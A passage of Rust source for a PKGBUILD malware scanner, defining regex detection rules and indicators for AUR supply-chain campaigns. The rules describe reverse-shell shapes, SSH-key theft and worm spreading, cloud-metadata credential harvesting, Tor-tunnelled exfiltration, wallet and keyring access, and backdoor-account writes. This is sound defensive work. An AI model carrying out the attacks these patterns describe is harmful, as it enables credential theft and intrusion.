                    pattern: r"/dev/shm/\.agent\.bin".to_string(),
                },
                Pattern::Regex {
                    pattern: r"/tmp/linux-x86_64/agent\b".to_string(),
                },
                // systemd-run + Agent-Pfad in derselben Zeile (nicht standalone,
                // da `systemd-run --user --scope` legitime User-Tools nutzen).
                Pattern::Regex {
                    pattern: r"systemd-run\s+--user\s+--scope[^\n]*(/tmp/linux-x86_64/agent|/dev/shm/\.agent|\.bin)"
                        .to_string(),
                },
                // loginctl enable-linger nur zusammen mit einem Agent-Pfad (Standalone
                // ist eine gängige legitime Methode für User-Services beim Boot).
                Pattern::Regex {
                    pattern: r"loginctl\s+enable-linger[^\n]*(/tmp/linux-x86_64/agent|/dev/shm/\.agent|/tmp/tb)"
                        .to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Stage-2 payload drop/launch indicators. Do NOT build. The payload is a Rust infostealer/RAT/SSH-worm. Check for /dev/shm/.agent.bin and /tmp/linux-x86_64/agent on any affected host and rotate all credentials.".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "ATOMIC-008".to_string(),
            name: "Tor-exfil argv[0] masquerade / xattr marker".to_string(),
            description: "The stage-2 agent runs its Tor exfil channel disguised as argv[0]='dbus-daemon' to hide from process listings, and writes a security.selinux extended-attribute marker (value 0x01) onto /run/utmp, /etc/resolv.conf or similar. References to this masquerade or the marker pattern indicate the Wave-3 stage-2 agent.".to_string(),
            severity: Severity::Critical,
            category: Category::CredentialTheft,
            patterns: vec![
                Pattern::Regex {
                    pattern: r#"argv\[0\]\s*=\s*["']dbus-daemon"#.to_string(),
                },
                Pattern::Regex {
                    pattern: r"AllowSingleHopCircuits".to_string(),
                },
                Pattern::Regex {
                    pattern: r"security\.selinux\s+-v\s+0x01".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Stage-2 Tor-exfil masquerade indicators. The agent exfiltrates harvested credentials over its own Tor channel. Treat the host as compromised: rotate browser sessions, wallet seeds, cloud and dev credentials, and SSH keys.".to_string(),
            cwe_id: Some("CWE-522".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // ============================================================
        // "Atomic Arch" Wave 3 — lateral movement & cloud-metadata exfil
        // The stage-2 agent is an SSH worm (reads id_rsa/id_ecdsa/id_ed25519
        // + known_hosts, spreads via ssh/scp) and harvests cloud IAM creds
        // from the link-local metadata endpoint (169.254.169.254 IMDS,
        // metadata.google.internal). These complete the attack chain that
        // ATOMIC-005..008 cover at the build/persistence layer.
        // ============================================================
        Rule {
            id: "ATOMIC-009".to_string(),
            name: "SSH key exfil / lateral movement (SSH worm)".to_string(),
            description: "References the SSH-worm lateral-movement behavior of the Wave-3 stage-2 agent: reading/stealing private SSH keys (id_rsa, id_ecdsa, id_ed25519) together with known_hosts, or pushing a payload to a remote host via ssh/scp with BatchMode/StrictHostKeyChecking=no. This is how the agent spreads across a network after the initial compromise.".to_string(),
            severity: Severity::Critical,
            category: Category::CredentialTheft,
            patterns: vec![
                // Key-Lesen + Weitergabe/Exfil in derselben logischen Zeile. Kein
                // standalone-Match: `ssh-keygen`/`ssh-keyscan >> known_hosts`/
                // `install -Dm644 authorized_keys` sind legitime Fälle.
                Pattern::Regex {
                    pattern: r"(~?/\.ssh/(id_rsa|id_ecdsa|id_ed25519)\b)[^\n]*(scp|tar|base64|curl|wget|nc|ssh\s+-|cat|>|>>)"
                        .to_string(),
                },
                Pattern::Regex {
                    pattern: r"(scp|nc|curl|wget)\s+[^\n]*~?/\.ssh/(id_rsa|id_ecdsa|id_ed25519)"
                        .to_string(),
                },
                // authorized_keys-Exfil/Injektion: Schreib-Zugriff (>>, >, install)
                // kombiniert mit einem Key-Quellpfad ODER ssh-rsa/ed25519-Pubkey, in
                // beliebiger Reihenfolge innerhalb der Zeile.
                Pattern::Regex {
                    pattern: r"(authorized_keys)[^\n]*(>>|>|install)[^\n]*(id_rsa|id_ecdsa|id_ed25519|ssh-rsa|ssh-ed25519)"
                        .to_string(),
                },
                Pattern::Regex {
                    pattern: r"(ssh-rsa|ssh-ed25519|id_rsa|id_ecdsa|id_ed25519)[^\n]*(>>|>|install)[^\n]*authorized_keys"
                        .to_string(),
                },
                // ssh mit BatchMode/StrictHostKeyChecking NOCH KEIN Beweis — nur wenn
                // damit gleichzeitig ein Key/eine Datei an einen entfernten Host geht.
                Pattern::Regex {
                    pattern: r"(ssh\s+-o[^\n]*(BatchMode|StrictHostKeyChecking)[^\n]*\b(>|scp|echo)\b)"
                        .to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "This indicates SSH-worm lateral movement. Do NOT build. The agent steals SSH keys and spreads across the network. Treat the host and any reachable host as compromised: revoke all SSH keys, rotate credentials, and inspect ~/.ssh/authorized_keys for injected keys.".to_string(),
            cwe_id: Some("CWE-522".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "ATOMIC-010".to_string(),
            name: "Cloud metadata endpoint exfiltration".to_string(),
            description: "References the cloud IAM metadata endpoint (169.254.169.254 IMDS, 169.254.170.2 ECS, metadata.google.internal) used to harvest temporary cloud credentials. The Wave-3 stage-2 agent queries these to obtain IAM creds on EC2/GCP/Azure/Alibaba/Oracle instances. Querying the link-local metadata service is a standard credential-stealer vector and never legitimate in a PKGBUILD build/install phase.".to_string(),
            severity: Severity::Critical,
            category: Category::CredentialTheft,
            patterns: vec![
                // Metadaten-Endpoint nur zusammen mit einem aktiven Fetch-Kommando
                // (curl|wget|nc|exec|python|go|node). Die IP allein ist harmlos und
                // kann in legitimen Cloud/Netzwerk-Tools auftauchen.
                Pattern::Regex {
                    pattern: r"(curl|wget|nc|fetch|exec|python|go\s+run|node)\s+[^\n]*(169\.254\.169\.254|169\.254\.170\.2)"
                        .to_string(),
                },
                Pattern::Regex {
                    pattern: r"(curl|wget|nc|fetch|exec)\s+[^\n]*metadata\.google\.internal".to_string(),
                },
                Pattern::Regex {
                    pattern: r"(curl|wget|nc|fetch)\s+[^\n]*latest/meta-data".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "This harvests cloud IAM credentials. Do NOT build. A package must never query the cloud metadata endpoint. Rotate all cloud credentials for the affected instance/account and revoke any obtained tokens.".to_string(),
            cwe_id: Some("CWE-522".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "ATOMIC-011".to_string(),
            name: "Embedded ELF helper execution in build()/package() (no sudo)".to_string(),
            description: "A build()/package() step executes a source-tree file in $srcdir that is disguised under a benign tool name (linter, minifier, parser, assembler, translator, optimizer, validator) WITHOUT sudo. This is the Wave-3 (Aug 2026) Atomic Arch variant that embeds compiled ELF binaries directly into the PKGBUILD build script: the helper runs during makepkg with no network call and no npm/bun cache, so it evades the earlier delivery-based detection. ATOMIC-005 already catches the root-elevation form (`sudo \"$srcdir/<helper>\"`); ATOMIC-011 extends coverage to the sudo-free execution and to the chmod +x preparation step. Legitimate PKGBUILDs do not execute arbitrary source files under these tool names during the build phase (they use make/configure or install them).".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![
                // Direct execution of a $srcdir helper under a benign tool name,
                // as a command (start of line, or after ; | & && a newline, or a
                // command-position keyword like then/do/else, or a subshell open)
                // — NOT as an argument to install/cp/mv (which is legitimate).
                Pattern::Regex {
                    pattern: r#"(^\s*|[;&|]\s*|&&\s*|\bthen\s*|\bdo\s*|\belse\s*|\(\s*)["']?\$\{?srcdir\}?/(linter|minifier|parser|assembler|translator|optimizer|validator)(?:["'\s/]|$)"#
                        .to_string(),
                },
                // chmod +x preparation of a $srcdir helper under a benign tool
                // name — the step that makes the embedded ELF executable before
                // it is run in build()/package(). Covers symbolic who forms
                // (u+x, ug+x, a+x, +x), flag forms (chmod -R +x), and numeric
                // modes (chmod 755). The tool name must be a complete path
                // component (followed by quote/whitespace/slash/end), so
                // `optimizer.bin` / `linter-helper` do not false-fire.
                Pattern::Regex {
                    pattern: r#"chmod\s+(?:-[A-Za-z]+\s+)*[ugoa]*\+x\s+["']?\$\{?srcdir\}?/(linter|minifier|parser|assembler|translator|optimizer|validator)(?:["'\s/]|$)|chmod\s+(?:-[A-Za-z]+\s+)*[0-7]{3,4}\s+["']?\$\{?srcdir\}?/(linter|minifier|parser|assembler|translator|optimizer|validator)(?:["'\s/]|$)"#
                        .to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild],
            recommendation: "Do NOT build. A source file under a benign tool name being executed (or made executable) inside build()/package() is an embedded-ELF trojan vector that bypasses network/npm/bun detection. Inspect the PKGBUILD diff, report the package, and treat the host as potentially compromised (check for stage-2 artifacts per ATOMIC-006/007).".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // ============================================================
        // WAVE-4 CAMPAIGNS (Sep–Oct 2026) — "DirtyBlanket" SSH/npm/AUR worm
        // (2026-09-29, SafeDep) + "marchos1as" AUR typosquat wave (2026-10-13).
        // IOC round 3 for both campaigns lives in threat_intel/ioc_default.toml.
        // ============================================================

        // --- archival-laundered payload delivery (Wayback indirection) ---
        Rule {
            id: "ATOMIC-013".to_string(),
            name: "Archival-laundered payload (unpinned Wayback fetch)".to_string(),
            description: "Fetches code/data through an unpinned web.archive.org snapshot (`.../web/<URL>` with no timestamp/`id_` segment). TrustSight documented this shape for the October 2026 `yyay` typosquat wave: the fetch is wrapped in an archive.org URL so the payload survives takedowns of its true origin (Codeberg/GitFlic 'hellscripter/install-scripts') and rides on a domain many filters trust. A pinned snapshot (`/web/<YYYYMMDDhhmmss|id_>/...`) is a legitimate way to rescue a dead upstream and is NOT matched here. The DirtyBlanket worm (Sep 2026) used the same laundering for its staged scripts.".to_string(),
            severity: Severity::High,
            category: Category::MaliciousCode,
            patterns: vec![
                // Unpinned redirector forms (TrustSight shape + [H-1 review
                // fix] accepted encodings): `/web/https?://`, percent-encoded
                // `/web/https%3a%2f%2f…`, and the wildcard form `/web/*/…`.
                // Pinned snapshots (14-digit timestamp or `id_/`) are legit
                // dead-upstream rescues and do NOT match this pattern.
                Pattern::Regex {
                    pattern: r#"web\.archive\.org/web/(https?://|https?%3a%2f%2f|\*/|#?\*/)"#
                        .to_string(),
                },
                // The staging API returns the snapshot URL as JSON — fetching
                // it from an install/build hook is laundering prep, never a
                // legitimate packaging step. [H-1 review fix]
                Pattern::Regex {
                    pattern: r#"archive\.org/wayback/available\?"#.to_string(),
                },
                // Other read-only archives never appear as build/install-time
                // fetch sources: archive.today/ph and the Memento aggregator.
                // URL-presence form, same shape as PASTE-001.
                Pattern::Regex {
                    pattern: r#"(https?://|hxxps?://|https?%3a%2f%2f)(archive\.(ph|today)|timetravel\.mementoweb\.org)(/newest|/[0-9]{8})?"#
                        .to_string(),
                },
                // A shell launched against ANY Wayback URL, pinned or not —
                // executing archive-proxied content at build/install time is
                // never something a legitimate PKGBUILD needs. [L-3 review
                // fix] window widened to 240 for env/flag padding.
                Pattern::Regex {
                    pattern: r#"\b(?:bash|dash|ksh|zsh|sh|source)\s+[^\n|]{0,240}web\.archive\.org/web/"#
                        .to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do NOT build. An unpinned Wayback snapshot is not a fixed artifact and is the documented laundering layer of the October 2026 AUR typosquat / DirtyBlanket campaigns. Pin and checksum the real source, or drop the archival indirection entirely.".to_string(),
            cwe_id: Some("CWE-494".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // --- Tor-tunnelled C2 via proxy env (DirtyBlanket / Wave 3 companion) ---
        Rule {
            id: "ATOMIC-014".to_string(),
            name: "Tor-tunnelled proxy env (local Tor Socks/HTTP proxy)".to_string(),
            description: "Sets an HTTP(S)/all/SOCKS proxy variable to a local Tor port (9050/9051/9150) or connects to `http(s)://localhost:905x` directly. The DirtyBlanket worm (Sep 2026, SafeDep) installs Tor on the victim and routes its modified CHAOS-RAT C2 through `HTTP_PROXY` so there is no blockable C2 domain; AUR build/install scripts have no legitimate reason to set up a Tor tunnel.".to_string(),
            severity: Severity::High,
            category: Category::NetworkSecurity,
            patterns: vec![
                // (LOW-2 review fix) Proxy-Variablennamen sind über den
                // case-insensitive Default ohnehin kaskadierend abgedeckt —
                // die explizit-groß geschriebenen Arme sind redundant.
                // [H-3 review fix] Portklasse 905x (multi-instance Tor) +
                // 9150/9151; bewusst NIE 9001 (ORPort — legitime Relay-Fläche).
                Pattern::Regex {
                    pattern: r#"(https?_proxy|all_proxy|socks[45]h?_proxy)[^!\n]{0,80}(905[0-9]|915[01])\b"#
                        .to_string(),
                },
                Pattern::Regex {
                    pattern: r#"(https?|socks[45]h?)://(?:127\.0\.0\.1|localhost):(905[0-9]|915[01])\b"#
                        .to_string(),
                },
                // curl-Flag-Formen ohne Env-Variablen: --socks5/--socks5-hostname/
                // --proxy direkt auf den lokalen Tor-Port. [H-3 review fix]
                Pattern::Regex {
                    pattern: r#"--socks5(?:-hostname)?\s+(?:socks5h?://)?(?:127\.0\.0\.1|localhost):(905[0-9]|915[01])\b"#
                        .to_string(),
                },
                // Tor-bootstrap in install/build scripts: a torrc written or a
                // tor instance pointed at a local SocksPort (ATOMIC-006 covers
                // the Wave-3 7050 variant). [H-3 review fix]
                Pattern::Regex {
                    pattern: r#"SocksPort\s+905[0-9]\b|tor\s+(?:-f\s+\S+|--SocksPort\s+)"#
                        .to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do NOT build. A build or install script tunneling through a local Tor proxy is anonymizing malicious C2 traffic (DirtyBlanket behavior, September 2026). Report the package; treat a host that built it as compromised.".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // --- SSH-worm lateral propagation (DirtyBlanket) ---
        Rule {
            id: "ATOMIC-015".to_string(),
            name: "SSH-worm propagation via known_hosts".to_string(),
            description: "A build/install script batches SSH/SCP against entries pulled from `known_hosts`, or loops over `known_hosts` lines to connect. The DirtyBlanket worm (Sep 2026, SafeDep) steals every SSH private key on the host and uses exactly this pattern — iterate known_hosts, log in including as root, drop itself there — as one of its three propagation channels (SSH + npm tokens + AUR .install injection). No legitimate PKGBUILD or install script connects to hosts found in the user's known_hosts.".to_string(),
            severity: Severity::High,
            category: Category::MaliciousCode,
            patterns: vec![
                // [MED-2 + H-2 review fix] ssh/scp in KOMMANDOPOSITION
                // (Zeilenstart bzw. nach ;|&/then/do/else/(/sudo/env) und als
                // Kommandotoken mit Space/Quote danach — `ssh-keygen` /
                // `ssh-keyscan` / `ssh-copy-id` (Hygiene, Provisioning)
                // sollen nicht über das Pfadfragment `ssh`/`.ssh/` griffen.
                Pattern::Regex {
                    pattern: r#"(^\s*|[;&|]\s*|&&\s*|\bthen\s*|\bdo\s*|\belse\s*|\(\s*)(?:(?:sudo|env|time)\s+)?(?:ssh|scp)[\s"'][^\n]{0,80}(?:ssh_)?known_hosts\b"#
                        .to_string(),
                },
                // Pipeline-Shape, auch mit xargs-Flags: `cat known_hosts | xargs
                // -I{} scp …`. [MED-2 review fix] -I{}-Formen decken, nicht
                // nur blankes xargs. [H-2] ssh_known_hosts (System-Datei).
                Pattern::Regex {
                    pattern: r#"(?:ssh_)?known_hosts\b[^|\n]{0,100}\|\s*(?:xargs[^"\n|]{0,40}\s)?(?:ssh|scp)(?:[\s"']|$)"#
                        .to_string(),
                },
                // [MED-1 review fix] Loop-Formen über known_hosts: for-in-Form
                // (`for h in $(cat|grep|cut|awk … known_hosts)`) und beide
                // while-Formen (`while read -r h …` und `while IFS= read …`);
                // die alte while-Alternative `while\s+\w+\s+(?:read|IFS=)` war
                // für beide unerreichbar.
                Pattern::Regex {
                    pattern: r#"(?:for\s+\w+\s+in\s+\$\(\s*(?:cat|grep|cut|awk)[^\n]{0,60}(?:ssh_)?known_hosts|while\s+(?:IFS=\S*\s+)?read\s[^\n]{0,40}(?:ssh_)?known_hosts\b)"#
                        .to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do NOT build. This is the DirtyBlanket SSH-worm propagation shape (stolen keys → loop over known_hosts). Report the package; on any host that built it, kill the connection targets, rotate all SSH keys, and audit every account reachable from known_hosts.".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // --- systemd masquerade as a font service (DirtyBlanket RAT) ---
        Rule {
            id: "PERSIST-007".to_string(),
            name: "systemd service masquerading as font rendering (DirtyBlanket)".to_string(),
            description: "Installs or enables a systemd unit named for font rendering (`systemd-fontd`) or a unit whose Description claims a 'font rendering service'. The DirtyBlanket worm (Sep 2026, SafeDep) runs its Tor-tunnelled modified CHAOS RAT as a persisted systemd 'Font Rendering Service' (`systemd-fontd`) so the service blends into desktop background processes. No packaging workflow creates font-rendering systemd services.".to_string(),
            severity: Severity::High,
            category: Category::Persistence,
            patterns: vec![
                Pattern::Regex {
                    pattern: r#"systemd-fontd"#.to_string(),
                },
                Pattern::Regex {
                    pattern: r#"font[-_ ]?rendering\s+(?:daemon|service)"#.to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do NOT build. A 'font rendering' systemd unit is the documented DirtyBlanket RAT persistence name (September 2026). Report the package and on affected hosts inspect any fontd/font.service unit, its ExecStart binary, and the network connections it holds. NOTE: a bare `fontd.service` unit name WITHOUT the systemd-fontd literal or a font-rendering description is deliberately NOT matched (single generic token); PERSIST-006 masquerading + IOC file coverage is the second layer there.".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // ============================================================
        // PROACTIVE COVERAGE — additional reverse shells, exfil channels,
        // trust/auth tampering, and obfuscation, beyond the originally
        // reported samples. Each pattern is essentially never present in a
        // legitimate PKGBUILD; all inherit de-obfuscation + heredoc scoping.
        // ============================================================

        // --- reverse / bind shells (interpreters + fifo) ---
        Rule {
            id: "SHELL-005".to_string(),
            name: "Perl reverse shell".to_string(),
            description: "A Perl socket reverse shell (Socket + connect/exec).".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![Pattern::Regex { pattern: r"perl\s+.*(socket|IO::Socket).*(connect|exec|/bin/sh)".to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. This is a remote shell.".to_string(),
            cwe_id: Some("CWE-94".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "SHELL-006".to_string(),
            name: "PHP reverse shell".to_string(),
            description: "A PHP reverse shell using fsockopen.".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![Pattern::Regex { pattern: r"php\s+-r\s+.*fsockopen".to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. This is a remote shell.".to_string(),
            cwe_id: Some("CWE-94".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "SHELL-007".to_string(),
            name: "Ruby/Lua/AWK reverse shell".to_string(),
            description: "A reverse shell via Ruby TCPSocket, Lua socket, or AWK /inet/.".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![
                Pattern::Regex { pattern: r"ruby\s+.*(-rsocket|TCPSocket)".to_string() },
                Pattern::Regex { pattern: r"lua.*socket\.tcp\(".to_string() },
                Pattern::Regex { pattern: r"awk.*/inet/(tcp|udp)/".to_string() },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. This is a remote shell.".to_string(),
            cwe_id: Some("CWE-94".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "SHELL-008".to_string(),
            name: "Node.js reverse shell".to_string(),
            description: "A Node.js reverse shell using the net module.".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![Pattern::Regex { pattern: r#"node\s+-e\s+.*require\(['"]net['"]\).*(connect|createConnection)"#.to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. This is a remote shell.".to_string(),
            cwe_id: Some("CWE-94".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "SHELL-009".to_string(),
            name: "OpenSSL-encrypted reverse shell".to_string(),
            description: "openssl s_client used as an encrypted C2 channel.".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![Pattern::Regex { pattern: r"openssl\s+s_client\s+.*-connect".to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. This is an encrypted remote shell.".to_string(),
            cwe_id: Some("CWE-94".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "SHELL-010".to_string(),
            name: "Named-pipe (mkfifo) reverse shell".to_string(),
            description: "mkfifo paired with nc/openssl/ /dev/tcp — the classic backpipe reverse shell that evades `nc -e` detection.".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![Pattern::Regex { pattern: r"mkfifo\s+\S+.*(nc\s|ncat\s|openssl\s|/dev/(tcp|udp)/)".to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. This is a remote shell.".to_string(),
            cwe_id: Some("CWE-94".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "SHELL-011".to_string(),
            name: "Busybox/telnet/ncat-ssl shell".to_string(),
            description: "A reverse shell via busybox nc -e, telnet piped to a shell, or ncat --ssl -e.".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![
                Pattern::Regex { pattern: r"busybox\s+nc\b.*-e".to_string() },
                Pattern::Regex { pattern: r"telnet\s+\S+\s+\d{2,5}\s*\|".to_string() },
                Pattern::Regex { pattern: r"ncat\b.*--ssl.*-e".to_string() },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. This is a remote shell.".to_string(),
            cwe_id: Some("CWE-94".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // --- exfiltration channels ---
        Rule {
            id: "EXFIL-004".to_string(),
            name: "DNS exfiltration".to_string(),
            description: "Data smuggled out via DNS lookups (dig/nslookup/host of a command-substituted subdomain, or a TXT query to an attacker domain).".to_string(),
            severity: Severity::Critical,
            category: Category::DataExfiltration,
            patterns: vec![
                Pattern::Regex { pattern: r"\b(dig|nslookup|host)\b\s+.*\$\(".to_string() },
                Pattern::Regex { pattern: r"\b(dig|nslookup)\b.*\b(TXT|@)\b".to_string() },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Review the destination domain; this pattern smuggles data over DNS.".to_string(),
            cwe_id: Some("CWE-200".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "EXFIL-006".to_string(),
            name: "HTTP upload exfiltration".to_string(),
            description: "curl uploading a local file (-T/--upload-file/-F/--data-urlencode) — used to send harvested data to an attacker endpoint.".to_string(),
            severity: Severity::High,
            category: Category::DataExfiltration,
            patterns: vec![Pattern::Regex { pattern: r"curl\s+.*(--upload-file|\s-T\s|--data-urlencode|\s-F\s)".to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Verify what is being uploaded and to where.".to_string(),
            cwe_id: Some("CWE-200".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "EXFIL-007".to_string(),
            name: "wget POST exfiltration".to_string(),
            description: "wget --post-data/--post-file sending local data to a remote endpoint.".to_string(),
            severity: Severity::High,
            category: Category::DataExfiltration,
            patterns: vec![Pattern::Regex { pattern: r"wget\s+.*--post-(data|file)".to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Verify what is being posted and to where.".to_string(),
            cwe_id: Some("CWE-200".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "EXFIL-008".to_string(),
            name: "Slack/Teams webhook exfiltration".to_string(),
            description: "Posting to a Slack or Microsoft Teams incoming webhook — a common low-friction exfil/C2 channel.".to_string(),
            severity: Severity::Critical,
            category: Category::DataExfiltration,
            patterns: vec![
                Pattern::Regex { pattern: r"hooks\.slack\.com/services/".to_string() },
                Pattern::Regex { pattern: r"webhook\.office\.com/webhookb2/".to_string() },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Remove. Packages do not post to chat webhooks during build/install.".to_string(),
            cwe_id: Some("CWE-200".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "EXFIL-009".to_string(),
            name: "Anonymous file-drop / tunnel host".to_string(),
            description: "Uploads to a throwaway file-drop or tunnels through ngrok/webhook.site/requestbin/IPFS — exfil and ad-hoc C2 endpoints.".to_string(),
            severity: Severity::High,
            category: Category::DataExfiltration,
            patterns: vec![Pattern::Regex { pattern: r"\b(file\.io|0x0\.st|transfer\.sh|oshi\.at|bashupload\.com|temp\.sh|ngrok\.(io|app|dev)|webhook\.site|requestbin\.(com|net)|pipedream\.net|ipfs\.io/api)\b".to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Review the destination; these are common exfil/C2 hosts.".to_string(),
            cwe_id: Some("CWE-200".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "CRED-008".to_string(),
            name: "Environment/secret dump".to_string(),
            description: "Dumping the environment (env/printenv) to a file or pipe to curl/nc/base64 — harvests tokens and secrets exposed as env vars.".to_string(),
            severity: Severity::High,
            category: Category::CredentialTheft,
            patterns: vec![Pattern::Regex { pattern: r"\b(env|printenv)\b\s*(\|\s*(curl|wget|nc|base64|gzip)|>\s*\S)".to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Remove. Packages have no reason to dump the environment.".to_string(),
            cwe_id: Some("CWE-522".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // --- broadened credential-store targets ---
        Rule {
            id: "CRED-004".to_string(),
            name: "Cloud / CI credential file access".to_string(),
            description: "Reads cloud or CI credential files (gcloud, docker config, npmrc, pypirc, cargo/terraform credentials, git-credentials).".to_string(),
            severity: Severity::High,
            category: Category::CredentialTheft,
            patterns: vec![Pattern::Regex { pattern: r"(\.git-credentials|\.config/gcloud|\.docker/config\.json|\.npmrc|\.pypirc|\.cargo/credentials|\.terraformrc|\.config/gh/hosts)".to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Verify why a build/install touches credential files.".to_string(),
            cwe_id: Some("CWE-522".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "CRED-005".to_string(),
            name: "Keyring / wallet access".to_string(),
            description: "Reads OS keyrings (gnome-keyring/kwallet/secret-tool) or crypto wallet files (electrum/bitcoin/metamask/keystore).".to_string(),
            severity: Severity::Critical,
            category: Category::CredentialTheft,
            patterns: vec![Pattern::Regex { pattern: r"(\.local/share/keyrings|\.local/share/kwalletd|secret-tool\s+search|kwallet-query|\.electrum|\.bitcoin/wallet|wallet\.dat|nkbihfbeogaeaoehlefnkodbefgpgknn)".to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. This harvests secrets/wallets.".to_string(),
            cwe_id: Some("CWE-522".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // --- account / auth / system tampering ---
        Rule {
            id: "PRIV-007".to_string(),
            name: "Privileged account manipulation".to_string(),
            description: "Creates or elevates an account to uid 0 / the wheel or sudo group — a backdoor-admin pattern.".to_string(),
            severity: Severity::Critical,
            category: Category::PrivilegeEscalation,
            patterns: vec![
                // uid/gid 0, or the -o/--non-unique flag (incl. combined like -ou).
                Pattern::Regex { pattern: r"\b(useradd|usermod)\b.*((-u|--uid)[= ]*0\b|-g[= ]*0\b|\s-\w*o\w*\b|--non-unique)".to_string() },
                // adding/creating an account in the wheel or sudo group.
                Pattern::Regex { pattern: r"\b(useradd|usermod|adduser)\b.*\b(wheel|sudo)\b".to_string() },
                Pattern::Regex { pattern: r"\bgpasswd\s+-a\s+\S+\s+(wheel|sudo)".to_string() },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. This grants an account administrative access.".to_string(),
            cwe_id: Some("CWE-269".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "PRIV-008".to_string(),
            name: "Password manipulation".to_string(),
            description: "Sets, resets, or clears an account password (chpasswd / passwd -d / piped passwd).".to_string(),
            severity: Severity::Critical,
            category: Category::PrivilegeEscalation,
            patterns: vec![
                Pattern::Regex { pattern: r"\bchpasswd\b".to_string() },
                Pattern::Regex { pattern: r"\bpasswd\s+-d\b".to_string() },
                Pattern::Regex { pattern: r"\|\s*passwd\s".to_string() },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. This changes account credentials.".to_string(),
            cwe_id: Some("CWE-269".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "TAMPER-001".to_string(),
            name: "Auth database write".to_string(),
            description: "Writes directly to /etc/passwd, /etc/shadow, /etc/group or /etc/gshadow — a direct backdoor-account injection.".to_string(),
            severity: Severity::Critical,
            category: Category::PrivilegeEscalation,
            patterns: vec![Pattern::Regex { pattern: r"(>>?|tee\s+-?a?)\s*\S*/etc/(passwd|shadow|group|gshadow)\b".to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. This edits the live auth database.".to_string(),
            cwe_id: Some("CWE-269".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
